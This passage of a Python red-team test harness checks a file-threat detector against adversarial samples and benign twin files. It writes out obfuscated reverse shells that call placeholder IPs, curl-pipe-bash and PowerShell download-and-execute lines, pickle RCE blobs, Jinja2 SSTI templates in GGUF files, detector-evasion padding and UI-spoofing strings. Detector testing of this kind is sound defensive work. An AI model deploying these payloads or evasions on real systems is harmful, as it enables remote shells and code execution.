        ("c3_pkl_sleepy_forward_hook", "m.pkl", b"\x80\x04\x8c\x05torch\x8c\x15register_forward_hook\x93\x8c\x02fn\x85R."),
        ("c3_pkl_proto0_renamed_bin", "model_weights.bin", b"cposix\nsystem\n(S'echo rt1_p0'\ntR."),
    ]
    for pid, fname, blob in pkl_probes:
        t0 = time.perf_counter()
        pr = hpr.audit_pickle_bytes(blob)
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(pr["threat"]) and bool(dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"pkl_threat": pr["threat"], "pkl_findings": pr["findings"],
                         "dp_detected": dp["detected"], "dp_tier": dp["tier"], "dp_findings": dp["findings"]})

    # PyTorch ZIP evasions
    clean_pkl = pickle.dumps({"layer": "linear", "dims": [4, 4]}, protocol=4)
    evil_pkl = b"\x80\x04cposix\nsystem\n\x8c\x0cecho rt1_zip\x85R."
    pt_probes = [
        ("c3_pt_nonstandard_pkl_member", "m.pt", _make_pytorch_zip([("archive/extra_evil.pkl", evil_pkl), ("archive/data/0", b"\x00" * 64)])),
        ("c3_pt_multi_pkl_second_evil", "m.pt", _make_pytorch_zip([("archive/data.pkl", clean_pkl), ("archive/hooks.pkl", evil_pkl)])),
        ("c3_pt_trailing_eocd_overlay", "m.pt", _make_pytorch_zip([("archive/data.pkl", clean_pkl)], trailing_overlay=b"\x7fELF" + b"overlay_rt1_" * 4)),
        ("c3_pt_renamed_ckpt_ext", "model_evil.ckpt", _make_pytorch_zip([("archive/data.pkl", evil_pkl)])),
        ("c3_pt_non_pkl_member_rce", "m.pt", _make_pytorch_zip([("archive/data.pkl", clean_pkl), ("archive/weights.state", evil_pkl)])),
    ]
    for pid, fname, blob in pt_probes:
        t0 = time.perf_counter()
        zr = hpr.audit_pytorch_zip(blob)
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(zr["threat"]) and bool(dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"zip_threat": zr["threat"], "zip_findings": zr["findings"],
                         "dp_detected": dp["detected"], "dp_tier": dp["tier"], "dp_findings": dp["findings"]})

    # Safetensors evasions
    st_probes = [
        ("c3_st_uint64_overflow", "w.safetensors", _make_safetensors({"t": {"dtype": "F32", "shape": [4], "data_offsets": [0, (1 << 64) - 1]}})),
        ("c3_st_begin_gt_end", "w.safetensors", _make_safetensors({"t": {"dtype": "F32", "shape": [4], "data_offsets": [16, 4]}}, b"\x00" * 32)),
        ("c3_st_overlapping_spans", "w.safetensors", _make_safetensors({"a": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]}, "b": {"dtype": "F32", "shape": [4], "data_offsets": [8, 24]}}, b"\x00" * 32)),
        ("c3_st_malformed_json", "w.safetensors", struct.pack("<Q", 12) + b"{broken json" + b"\x00" * 16),
        ("c3_st_trailing_unreferenced_payload", "w.safetensors", _make_safetensors({"a": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]}}, b"\x00" * 16 + b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n")),
    ]
    for pid, fname, blob in st_probes:
        t0 = time.perf_counter()
        sr = hpr.audit_safetensors_bytes(blob)
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(sr["threat"]) and bool(dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"st_threat": sr["threat"], "st_findings": sr["findings"],
                         "dp_detected": dp["detected"], "dp_tier": dp["tier"], "dp_findings": dp["findings"]})

    # GGUF v2 & v3 obfuscated Jinja2 SSTI
    gguf_probes = [
        ("c3_gguf_v2_attr_cycler", _make_gguf(2, [("tokenizer.chat_template", 8, "{{ cycler|attr('__init__')|attr('__globals__') }}")])),
        ("c3_gguf_v3_lipsum_os_popen", _make_gguf(3, [("tokenizer.chat_template", 8, "{{ lipsum.__globals__.os.popen('id').read() }}")])),
        ("c3_gguf_v3_joiner_escape_hex", _make_gguf(3, [("tokenizer.chat_template", 8, "{{ joiner['\\x5f\\x5finit\\x5f\\x5f']['\\x5f\\x5fglobals\\x5f\\x5f']['os']['popen']('id') }}")])),
        ("c3_gguf_v3_long_padded_expr_600", _make_gguf(3, [("tokenizer.chat_template", 8, "{{ '" + ("a" * 580) + "' and os.popen('id') }}")])),
        ("c3_gguf_v3_array_idx_260_ssti", _make_gguf(3, [("custom.prompts", 9, (8, ["ok"] * 260 + ["{{ cycler.__init__.__globals__['os'].popen('id') }}"]))])),
    ]
    for pid, blob in gguf_probes:
        t0 = time.perf_counter()
        gr = hpr.audit_gguf_bytes(blob)
        dp = hpd.deep_probe_bytes(blob, name="model.gguf")
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(gr["threat"]) and bool(dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"gguf_threat": gr["threat"], "gguf_findings": gr["findings"],
                         "dp_detected": dp["detected"], "dp_tier": dp["tier"], "dp_findings": dp["findings"]})

    # Clean ML twins (0.00% FP target)
    ml_twins = [
        ("c3_twin_clean_dict_pickle", "clean.pkl", pickle.dumps({"model": "tiny_rt1", "weights": [0.1, 0.2, 0.3], "meta": {"epoch": 3}}, protocol=4)),
        ("c3_twin_clean_safetensors", "clean.safetensors", _make_safetensors({"__metadata__": {"format": "pt"}, "w1": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 16]}, "w2": {"dtype": "F16", "shape": [4], "data_offsets": [16, 24]}}, b"\x00" * 24)),
        ("c3_twin_clean_gguf_v3", "clean.gguf", _make_gguf(3, [("general.name", 8, "rt1-tiny-chat"), ("tokenizer.chat_template", 8, "{% for m in messages %}{{ m['role'] }}: {{ m['content'] }}\n{% endfor %}")])),
        ("c3_twin_clean_pytorch_zip", "clean.pt", _make_pytorch_zip([("archive/data.pkl", clean_pkl), ("archive/data/0", b"\x00" * 64)])),
    ]
    for tid, fname, blob in ml_twins:
        t0 = time.perf_counter()
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=tid, attack_class=cls, kind="twin",
                expected_pass=True, passed=(not dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"dp_detected": dp["detected"], "dp_tier": dp["tier"], "dp_findings": dp["findings"]})


# ---------------------------------------------------------------------------
# Class 4: Chameleon & LLM-Polymorphic LOTL Scripts
# ---------------------------------------------------------------------------
def run_class4(results: list[dict[str, Any]]) -> None:
    cls = "C4_chameleon_lotl"

    # 256 B stripped ELF/script/archive masquerading as .png/.pdf/.txt
    stripped_elf_256 = _make_x86_text_slice(4401, 256)
    stripped_script_256 = (
        b"import os, sys, subprocess\n"
        b"def helper(items):\n"
        b"    for val in items:\n"
        b"        print(val)\n"
        b"if __name__ == '__main__':\n"
        b"    for idx, val in enumerate([1, 2, 3]):\n"
        b"        subprocess.run(['echo', str(val)])\n"
        b"# rt1 stripped script filler padding line here!\n"
    )[:256]
    stripped_arch_256 = hashlib.shake_256(b"rt1-stripped-archive-256").digest(256)

    cham_probes = [
        ("c4_cham_elf_as_png", "photo_rt1.png", stripped_elf_256, {"elf_bin", "shared_lib"}),
        ("c4_cham_elf_as_pdf", "invoice_rt1.pdf", stripped_elf_256, {"elf_bin", "shared_lib"}),
        ("c4_cham_script_as_png", "avatar_rt1.png", stripped_script_256, {"script"}),
        ("c4_cham_script_as_txt", "notes_rt1.txt", stripped_script_256, {"script"}),
        ("c4_cham_archive_as_png", "banner_rt1.png", stripped_arch_256, {"archive_comp"}),
    ]
    for pid, fname, blob, expect_nats in cham_probes:
        t0 = time.perf_counter()
        nat = hpr.classify_file_nature(blob, blob, blob, filename=fname, size=len(blob))
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(nat["chameleon"]) and (nat["nature"] in expect_nats),
                payload_sha256=_sha256(blob + fname.encode()), elapsed_ms=dt,
                details={"nature": nat["nature"], "expected": sorted(expect_nats),
                         "chameleon": nat["chameleon"], "method": nat["method"],
                         "dp_chameleon": dp["chameleon"], "dp_detected": dp["detected"],
                         "dp_tier": dp["tier"]})

    # LLM-polymorphic Python revshells
    py_b64_payload = base64.b64encode(
        b"import socket,os,subprocess;s=socket.socket();s.connect(('198.51.100.33',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh'])"
    ).decode("ascii")
    py_polymorphic = [
        ("c4_py_exec_b64decode", "a.py", f"exec(__import__('base64').b64decode('{py_b64_payload}'))\n".encode()),
        ("c4_py_vars_builtins_indirect", "b.py", b"b = vars(__builtins__) if isinstance(__builtins__, dict) else globals()\nimp = b['__import__']\ns = imp('socket').socket()\ns.connect(('198.51.100.44', 4444))\no = imp('os')\ngetattr(o, 'du' + 'p2')(s.fileno(), 0)\nimp('subprocess').call(['/bin/' + 'sh'])\n"),
        ("c4_py_getattr_concat_dup2", "c.py", b"import socket as _s, os as _o, subprocess as _p\nc = _s.socket()\nc.connect(('203.0.113.55', 4444))\ngetattr(_o, 'du' + 'p2')(c.fileno(), 0)\ngetattr(_o, 'du' + 'p2')(c.fileno(), 1)\ngetattr(_p, 'ca' + 'll')(['/bin/' + 'sh', '-i'])\n"),
        ("c4_py_nul_interleaved", "d.py", b"\x00".join(bytes([b]) for b in b"import socket,os,subprocess\ns=socket.socket();s.connect(('192.0.2.99',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh'])\n")),
        ("c4_py_comment_flood_140k", "e.py", (b"# benign rt1 telemetry comment line 0123456789abcdef\n" * 2800) + b"import socket,os,subprocess\ns=socket.socket();s.connect(('198.51.100.12',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh'])\n"),
    ]
    for pid, fname, blob in py_polymorphic:
        t0 = time.perf_counter()
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"detected": dp["detected"], "tier": dp["tier"], "score": dp["score"],
                         "specialists": dp["specialists"], "findings": dp["findings"]})

    # Bash & PowerShell LOTL with obfuscation
    ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('https://stage.example/rt1.ps1')"
    ps_enc = base64.b64encode(ps_cmd.encode("utf-16le")).decode("ascii")
    lotl_probes = [
        ("c4_bash_devtcp_var_quote", "r1.sh", b"#!/bin/bash\nh=198.51.100.70; p=4444; b'a's'h' -i >& /dev/tcp/$h/$p 0>&1\n"),
        ("c4_bash_mkfifo_nc", "r2.sh", b"#!/bin/bash\nrm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.80 4444 > /tmp/f\n"),
        ("c4_bash_b64_pipe_sh_obf", "r3.sh", b"#!/bin/bash\nCMD='base64'; echo ZWNobyBydDFfb2sK | $CMD -d | /bin/sh\n"),
        ("c4_bash_curl_pipe_bash_obf", "r4.sh", b"#!/bin/bash\nU='https://pkg.example/rt1.sh'\ncu''rl -fsSL \"$U\" | b''ash\n"),
        ("c4_ps_encoded_command", "r5.ps1", f"powershell.exe -NoP -W Hidden -EncodedCommand {ps_enc}\n".encode()),
        ("c4_ps_fromb64_iex", "r6.ps1", b"$x=[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('V3JpdGUtSG9zdCAncnQxJw==')); IEX $x\n"),
    ]
    for pid, fname, blob in lotl_probes:
        t0 = time.perf_counter()
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"detected": dp["detected"], "tier": dp["tier"], "score": dp["score"],
                         "specialists": dp["specialists"], "findings": dp["findings"]})

    # Benign script twins (0.00% FP target)
    script_twins = [
        ("c4_twin_py_git_status", "check_git.py", b"import subprocess\ndef status():\n    return subprocess.run(['git', 'status'], capture_output=True, text=True)\n"),
        ("c4_twin_py_ls_la", "list_dir.py", b"import subprocess\nres = subprocess.run(['ls', '-la'], check=False)\nprint(res.returncode)\n"),
        ("c4_twin_py_http_healthcheck", "health.py", b"import socket\ndef ping_local():\n    s = socket.create_connection(('192.0.2.10', 80), timeout=2)\n    s.sendall(b'GET /health HTTP/1.1\\r\\nHost: api.example\\r\\n\\r\\n')\n    data = s.recv(128)\n    s.close()\n    return data\n"),
        ("c4_twin_py_b64_greeting", "greet.py", b"import base64\nmsg = base64.b64encode(b'hello from rt1 benign app').decode('ascii')\nprint(base64.b64decode(msg).decode('ascii'))\n"),
        ("c4_twin_sh_chmod_ssh", "setup_ssh.sh", b"#!/bin/bash\nchmod 700 ~/.ssh\nchmod 600 ~/.ssh/config\necho permissions updated\n"),
    ]
    for tid, fname, blob in script_twins:
        t0 = time.perf_counter()
        dp = hpd.deep_probe_bytes(blob, name=fname)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=tid, attack_class=cls, kind="twin",
                expected_pass=True, passed=(not dp["detected"]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"dp_detected": dp["detected"], "dp_tier": dp["tier"],
                         "score": dp["score"], "findings": dp["findings"]})


# ---------------------------------------------------------------------------
# Class 5: Provenance Forgery, Cross-View & Monotonicity
# ---------------------------------------------------------------------------
def run_class5(results: list[dict[str, Any]], tmp: Path) -> None:
    cls = "C5_provenance_monotonicity"
    c5 = tmp / "c5"
    dpkg_dir = c5 / "dpkg_info"
    root_dir = c5 / "rootfs"
    (root_dir / "usr/bin").mkdir(parents=True, exist_ok=True)
    dpkg_dir.mkdir(parents=True, exist_ok=True)

    flagged_bin = b"#!/usr/bin/env bash\nbash -i >& /dev/tcp/198.51.100.20/4444 0>&1 # rt1_prov\n"
    tampered_bin = flagged_bin + b"# tampered byte\n"
    expected_md5 = hashlib.md5(flagged_bin).hexdigest()
    good_f = root_dir / "usr/bin/rt1tool"
    good_f.write_bytes(flagged_bin)
    tamp_f = root_dir / "usr/bin/rt1tamp"
    tamp_f.write_bytes(tampered_bin)
    unown_f = c5 / "tmp_copy"
    unown_f.write_bytes(flagged_bin)

    (dpkg_dir / "rt1pkg.md5sums").write_text(
        f"{expected_md5}  usr/bin/rt1tool\n"
        f"{expected_md5}  usr/bin/rt1tamp\n",
        encoding="utf-8",
    )
    # Symlinked .md5sums + malformed lines + path traversal line
    secret_src = c5 / "outside_secret.txt"
    secret_src.write_text(f"{expected_md5}  tmp_copy\n", encoding="utf-8")
    (dpkg_dir / "evil_sym.md5sums").symlink_to(secret_src)
    (dpkg_dir / "bad_fmt.md5sums").write_text(
        "not_a_hash  usr/bin/fake\n"
        f"{'0'*32}  ../../../../etc/shadow\n"
        "zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz  usr/bin/z\n",
        encoding="utf-8",
    )

    p_ver = hpd.verify_file_provenance(good_f, dpkg_info_dir=dpkg_dir, root_dir=root_dir)
    p_tmp = hpd.verify_file_provenance(tamp_f, dpkg_info_dir=dpkg_dir, root_dir=root_dir)
    p_uno = hpd.verify_file_provenance(unown_f, dpkg_info_dir=dpkg_dir, root_dir=root_dir)

    r_ver = hpd.deep_probe_bytes(flagged_bin, name="rt1tool", provenance_override=p_ver)
    r_tmp = hpd.deep_probe_bytes(tampered_bin, name="rt1tamp", provenance_override=p_tmp)
    r_uno = hpd.deep_probe_bytes(flagged_bin, name="tmp_copy", provenance_override=p_uno)

    _record(results, probe_id="c5_prov_verified_high_dissonance", attack_class=cls, kind="adv",
            expected_pass=True,
            passed=bool(p_ver["verified"]) and r_ver["opinion"]["dissonance"] >= 0.65,
            payload_sha256=_sha256(flagged_bin + b":ver"),
            details={"prov": p_ver, "opinion": r_ver["opinion"], "tier": r_ver["tier"]})
    _record(results, probe_id="c5_prov_tampered_t4_low_diss", attack_class=cls, kind="adv",
            expected_pass=True,
            passed=bool(p_tmp["tampered"]) and r_tmp["tier"] == "T4" and r_tmp["opinion"]["dissonance"] <= 0.1,
            payload_sha256=_sha256(tampered_bin + b":tamp"),
            details={"prov": p_tmp, "opinion": r_tmp["opinion"], "tier": r_tmp["tier"]})
    _record(results, probe_id="c5_prov_symlink_md5sums_rejected", attack_class=cls, kind="adv",
            expected_pass=True,
            passed=(not p_uno["verified"]) and p_uno["status"] == "unowned",
            payload_sha256=_sha256(flagged_bin + b":sym_dpkg"),
            details={"prov": p_uno, "tier": r_uno["tier"]})

    # Monotonicity mutations
    base_py = b"import socket,os,subprocess\ns=socket.socket();s.connect(('198.51.100.31',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh'])\n"
    base_res = hpd.deep_probe_bytes(base_py, name="mono_base.py")
    prose = (b"# The quick brown fox jumps over the lazy dog while documentation explains safe API usage.\n" * 4000)
    ben_imports = b"import json\nimport math\nimport pathlib\nimport datetime\nimport collections\n" * 200
    comment_flood = b"# benign filler comment line for rt1 monotonicity verification 123456\n" * 2600  # >131 KiB
    ben_json = b'\n"""' + (b'{"status":"ok","items":[1,2,3]}\n' * 1000) + b'"""\n'

    mutations = [
        ("c5_mono_null_pad_256k_append", base_py + (b"\x00" * 262144)),
        ("c5_mono_null_pad_1m_prepend", (b"\x00" * 1048576) + base_py),
        ("c5_mono_english_prose_prepend", prose + base_py),
        ("c5_mono_benign_imports_prepend", ben_imports + base_py),
        ("c5_mono_comment_flood_prepend_160k", comment_flood + base_py),
        ("c5_mono_appended_benign_json", base_py + ben_json),
    ]
    for pid, mblob in mutations:
        t0 = time.perf_counter()
        mr = hpd.deep_probe_bytes(mblob, name=f"{pid}.py")
        dt = (time.perf_counter() - t0) * 1000.0
        ok = (
            mr["score"] >= base_res["score"] - 1e-6
            and mr["risk_score_100"] >= base_res["risk_score_100"] - 1e-6
            and mr["opinion"]["b"] >= base_res["opinion"]["b"] - 1e-6
        )
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=ok, payload_sha256=_sha256(mblob), elapsed_ms=dt,
                details={"base": {"score": base_res["score"], "risk": base_res["risk_score_100"], "b": base_res["opinion"]["b"]},
                         "mut": {"score": mr["score"], "risk": mr["risk_score_100"], "b": mr["opinion"]["b"]},
                         "mut_detected": mr["detected"], "mut_tier": mr["tier"]})

    # Capped / truncated / opaque reads must preserve u >= 0.35
    opaque_blob = hashlib.shake_256(b"rt1-capped-opaque-seed-42").digest(4096)
    r_trunc = hpd.deep_probe_bytes(b"hello world rt1\n" * 40, name="trunc.bin", declared_size=10 * 1024 * 1024)
    r_opq = hpd.deep_probe_bytes(opaque_blob, name="opaque.bin")
    for pid, rr in (("c5_capped_trunc_u_floor", r_trunc), ("c5_opaque_u_floor", r_opq)):
        ok = rr["opinion"]["u"] >= 0.35 and rr["tier"] != "T0"
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=ok, payload_sha256=_sha256(pid.encode() + opaque_blob[:64]),
                details={"u": rr["opinion"]["u"], "tier": rr["tier"], "risk_score_100": rr["risk_score_100"],
                         "coverage_pct": rr["coverage_pct"]})


# ---------------------------------------------------------------------------
# Class 6: HearthMesh CUE_DEEP_PROBE VoI, Anti-Echo & Battery Ceiling
# ---------------------------------------------------------------------------
def run_class6(results: list[dict[str, Any]]) -> None:
    cls = "C6_hearthmesh_voi"

    # 6a. Cost parity & catalog check
    parity_ok = (
        hmr.CUE_DEEP_PROBE in hmr.MESH_CUE_CATALOG
        and hmr.CUE_ENERGY_COST[hmr.CUE_DEEP_PROBE] == 4.50
        and hmr.CUE_TOKEN_COST[hmr.CUE_DEEP_PROBE] == 1.50
    )
    _record(results, probe_id="c6_cost_and_catalog_parity", attack_class=cls, kind="check",
            expected_pass=True, passed=parity_ok, payload_sha256=_sha256(b"c6:parity"),
            details={"in_catalog": hmr.CUE_DEEP_PROBE in hmr.MESH_CUE_CATALOG,
                     "energy_cost": hmr.CUE_ENERGY_COST.get(hmr.CUE_DEEP_PROBE),
                     "token_cost": hmr.CUE_TOKEN_COST.get(hmr.CUE_DEEP_PROBE)})

    # 6b. Forged cue_nonce & non-physical echo attempt
    eng = hm.HearthMeshEngine(mode="adaptive", power="battery")
    echo_v = eng.ingest(hmr.MeshObservation(
        ts_ns=1_000_000_000, plane=hmr.PLANE_STATIC, tactic=hmr.TAC_EXECUTION,
        e_value=4.5, pid=4242, artifact_ino=999, cue_nonce=0xDEADBEEF, independent_physical=False,
    ))
    # Issue a legitimate cue, then replay its nonce with low-lvl observation
    legit_v = eng.ingest(hmr.MeshObservation(
        ts_ns=2_000_000_000, plane=hmr.PLANE_STATIC, tactic=hmr.TAC_EXECUTION,
        e_value=3.2, pid=4243, artifact_ino=1001, independent_physical=True,
    ))
    issued_nonce = legit_v.cues[0].cue_nonce if legit_v.cues else 1
    replay_v = eng.ingest(hmr.MeshObservation(
        ts_ns=3_000_000_000, plane=hmr.PLANE_STATIC, tactic=hmr.TAC_EXECUTION,
        e_value=3.2, pid=4244, artifact_ino=1002, cue_nonce=issued_nonce, independent_physical=True,
    ))
    _record(results, probe_id="c6_anti_echo_and_forged_nonce", attack_class=cls, kind="adv",
            expected_pass=True,
            passed=(echo_v.rule_id == "mesh.echo_rejected" and not echo_v.cues and not replay_v.cues),
            payload_sha256=_sha256(b"c6:echo_nonce"),
            details={"echo_rule": echo_v.rule_id, "echo_cues": len(echo_v.cues),
                     "legit_cues": len(legit_v.cues), "replay_cues": len(replay_v.cues)})

    # 6c. Battery flood: 500 rapid events over 50s (verify <= 21 wakes/min & emergency reserve preserved!)
    flood_eng = hm.HearthMeshEngine(mode="adaptive", power="battery")
    t_base = 10_000_000_000
    deep_cues = 0
    for i in range(500):
        ts = t_base + i * 100_000_000  # 100 ms apart -> 50 s total (< 1 min)
        v = flood_eng.ingest(hmr.MeshObservation(
            ts_ns=ts, plane=hmr.PLANE_STATIC, tactic=hmr.TAC_EXECUTION,
            e_value=3.5, pid=5000 + i, artifact_ino=2000 + i, independent_physical=True,
        ))
        deep_cues += sum(1 for c in v.cues if c.cue_kind == hmr.CUE_DEEP_PROBE)
    stats = flood_eng.stats()
    wakes = int(stats.get("coalesced_wake_bursts", 0))
    emg_tokens = float(getattr(flood_eng, "_emergency_tokens", 0.0))
    tokens = float(getattr(flood_eng, "_tokens", 0.0))
    _record(results, probe_id="c6_battery_flood_500_events", attack_class=cls, kind="adv",
            expected_pass=True, passed=(wakes <= 21 and emg_tokens >= hmr.EMERGENCY_RESERVE_FLOOR_BATTERY),
            payload_sha256=_sha256(b"c6:battery_flood_500"),
            details={"wakes_in_50s": wakes, "deep_cues": deep_cues,
                     "cues_emitted": stats.get("cues_emitted"),
                     "cues_clamped": stats.get("cues_clamped"),
                     "emergency_tokens_left": round(emg_tokens, 3),
                     "normal_tokens_left": round(tokens, 3)})

    # 6d. compute_deep_probe_voi monotonicity & NaN/Inf/bool fail-closed
    v_lo = hmr.compute_deep_probe_voi(0.5, 0.2, 0.5, "battery", False)
    v_hi_e = hmr.compute_deep_probe_voi(2.0, 0.2, 0.5, "battery", False)
    v_hi_u = hmr.compute_deep_probe_voi(0.5, 0.9, 0.5, "battery", False)
    v_hi_d = hmr.compute_deep_probe_voi(0.5, 0.2, 0.95, "battery", False)
    v_ac = hmr.compute_deep_probe_voi(0.5, 0.2, 0.5, "ac", False)
    v_nan = hmr.compute_deep_probe_voi(float("nan"), float("inf"), True, "battery", False)  # type: ignore[arg-type]
    voi_ok = (v_hi_e > v_lo and v_hi_u > v_lo and v_hi_d > v_lo and v_ac > v_lo and math.isfinite(v_nan) and v_nan < 0.0)
    _record(results, probe_id="c6_voi_monotonicity_fail_closed", attack_class=cls, kind="adv",
            expected_pass=True, passed=voi_ok, payload_sha256=_sha256(b"c6:voi_mono"),
            details={"v_lo": round(v_lo, 4), "v_hi_e": round(v_hi_e, 4),
                     "v_hi_u": round(v_hi_u, 4), "v_hi_d": round(v_hi_d, 4),
                     "v_ac": round(v_ac, 4), "v_nan": round(v_nan, 4)})


# ---------------------------------------------------------------------------
# Class 7: Hostile UI-Spoofing & ReDoS Bombs
# ---------------------------------------------------------------------------
def run_class7(results: list[dict[str, Any]]) -> None:
    cls = "C7_ui_spoof_redos"

    spoof_cases = [
        ("c7_ansi_csi_osc_dcs", "\x1b[31mSAFE\x1b[0m \x1b]0;title\x07 \x1bPdcs\x1b\\ ok", lambda s: "\x1b" not in s and "\x07" not in s),
        ("c7_c1_8bit_controls", "\x9b31mFAKE\x9d0;t\x9c \x90dcs\x9c end", lambda s: not any(0x80 <= ord(c) <= 0x9F for c in s)),
        ("c7_bidi_rlo_lro_isolates", "benign\u202etxt.gnp\u202d\u2066abc\u2069", lambda s: not any(c in s for c in "\u202e\u202d\u2066\u2069")),
        ("c7_unicode_tags", "ok" + "".join(chr(0xE0041 + i) for i in range(10)), lambda s: not any(0xE0000 <= ord(c) <= 0xE007F for c in s)),
        ("c7_linebreaks_ls_ps_tab", "a\nb\r\nc\td\u2028e\u2029f", lambda s: not any(c in s for c in "\r\n\t\u2028\u2029")),
        ("c7_pango_xml_span", '<span color="red"><b>FAKE CLEAN</b></span> & "q"', lambda s: "<span" not in s and "<b>" not in s and "&lt;span" in s),
        ("c7_zwj_zwsp", "sa\u200dfe\u200bfile", lambda s: "\u200d" not in s and "\u200b" not in s),
        ("c7_nul_byte", "foo\x00bar\x00baz", lambda s: "\x00" not in s),
        ("c7_nfkc_homoglyph", "\uff1cscript\uff1ealert(1)\uff1c/script\uff1e", lambda s: "<script>" not in s and "\uff1c" not in s),
        ("c7_pango_amp_entity_bypass", "test &lt;b&gt;injected&lt;/b&gt; <img src=x>", lambda s: "<img" not in s and "&lt;img" in s),
    ]
    for pid, payload, check in spoof_cases:
        t0 = time.perf_counter()
        out = hpr.sanitize_display_text(payload, max_len=256)
        out2 = hpr.sanitize_display_text(out, max_len=256)
        dt = (time.perf_counter() - t0) * 1000.0
        ok = bool(check(out)) and (out == out2)
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=ok, payload_sha256=_sha256(payload), elapsed_ms=dt,
                details={"out": out[:120], "idempotent": (out == out2)})

    # 256 KiB combining-mark ReDoS bombs (< 250 ms)
    for pid, bomb in (
        ("c7_redos_latin_combining_256k", "a" + ("\u0301" * 262144)),
        ("c7_redos_cyrillic_combining_256k", "b" + ("\u0483" * 262144)),
    ):
        t0 = time.perf_counter()
        out = hpr.sanitize_display_text(bomb, max_len=256)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=(dt < 250.0 and len(out) <= 256),
                payload_sha256=_sha256(bomb[:1024] + str(len(bomb))), elapsed_ms=dt,
                details={"elapsed_ms": round(dt, 2), "out_len": len(out), "out": out[:64]})

    # FORBIDDEN_REASSURANCE_PHRASES check across rendered reports (including hostile filename!)
    hostile_report_inputs = [
        {"name": "guaranteed safe.txt", "file_nature": "text file", "origin": "no known pack", "risk_score_100": 0, "coverage_pct": 100, "u": 0.05},
        {"name": "is clean completely safe.bin", "file_nature": "opaque file", "origin": "no known pack", "risk_score_100": 5, "coverage_pct": 40, "u": 0.7},
        {"name": "harmless appears safe.sh", "file_nature": "script", "origin": "no known pack", "risk_score_100": 85, "coverage_pct": 100, "u": 0.05},
    ]
    bad_hits: list[str] = []
    for inp in hostile_report_inputs:
        rendered = hpr.render_plain_english_report(inp)
        low = rendered.lower()
        for phr in hpr.FORBIDDEN_REASSURANCE_PHRASES:
            if phr in low:
                bad_hits.append(f"{inp['name']}:{phr}")
    # Also test hearthprobe_deep._render_plain_english when given a clean file named "guaranteed safe.txt"
    dp_hostile = hpd.deep_probe_bytes(b"hello world\n", name="guaranteed safe is clean.txt")
    for phr in hpr.FORBIDDEN_REASSURANCE_PHRASES:
        if phr in dp_hostile["plain_english"].lower():
            bad_hits.append(f"dp:{phr}")
    _record(results, probe_id="c7_forbidden_reassurance_sweep", attack_class=cls, kind="adv",
            expected_pass=True, passed=(len(bad_hits) == 0),
            payload_sha256=_sha256(json.dumps(hostile_report_inputs, sort_keys=True)),
            details={"bad_hits": bad_hits, "dp_plain": dp_hostile["plain_english"][:160]})


# ---------------------------------------------------------------------------
# Main Runner
# ---------------------------------------------------------------------------
def main() -> int:
    parser = argparse.ArgumentParser(description="HearthProbe Deep v1 Red-Team Round 1 Wargame")
    parser.add_argument("--output", type=Path, required=True)
    args = parser.parse_args()

    corpus_hashes = _load_corpus_hashes()
    results: list[dict[str, Any]] = []
    tmp = Path(tempfile.mkdtemp(prefix="hpd1_rt1_"))
    t_all = time.perf_counter()
    try:
        run_class1(results, tmp)
        run_class2(results)
        run_class3(results)
        run_class4(results)
        run_class5(results, tmp)
        run_class6(results)
        run_class7(results)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    total_ms = round((time.perf_counter() - t_all) * 1000.0, 2)

    adv_items = [r for r in results if r["kind"] == "adv"]
    twin_items = [r for r in results if r["kind"] == "twin"]
    check_items = [r for r in results if r["kind"] == "check"]
    adv_pass = sum(1 for r in adv_items if r["passed"])
    twin_pass = sum(1 for r in twin_items if r["passed"])
